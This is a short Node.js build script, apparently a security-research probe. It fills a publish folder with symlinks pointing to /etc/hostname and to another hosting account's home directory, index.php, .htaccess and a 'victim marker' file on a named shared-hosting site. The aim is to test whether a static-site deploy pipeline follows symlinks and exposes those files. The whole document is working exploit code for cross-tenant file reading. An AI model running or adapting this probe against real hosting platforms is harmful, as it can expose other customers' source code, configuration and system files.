// hgr research: symlink publish probe (own accounts only)
const fs=require('fs');
fs.rmSync('dist',{recursive:true,force:true});fs.mkdirSync('dist');
fs.writeFileSync('dist/index.html','<h1>hgr symlink probe</h1>');
fs.writeFileSync('dist/hgr-own.txt','HGR-OWN-MARKER-S7');
const L={'l_etc_hostname.txt':'/etc/hostname','l_own_pkg.txt':process.cwd()+'/package.json','l_x_dir':'/home/u529310606/domains/velvety-yellow-bear-46.hostingersite.com/public_html','l_x_index.txt':'/home/u529310606/domains/velvety-yellow-bear-46.hostingersite.com/public_html/index.php','l_x_ht.txt':'/home/u529310606/domains/velvety-yellow-bear-46.hostingersite.com/public_html/.htaccess','l_x_marker.txt':'/home/u529310606/domains/velvety-yellow-bear-46.hostingersite.com/public_html/hgr-victim-marker.txt','l_x_home':'/home/u529310606'};
for(const [k,v] of Object.entries(L)){try{fs.symlinkSync(v,'dist/'+k)}catch(e){console.log('HGRERR',k,e.code)}}
console.log('HGRDONE '+JSON.stringify(fs.readdirSync('dist').map(f=>{try{return f+' -> '+fs.readlinkSync('dist/'+f)}catch(e){return f}})));
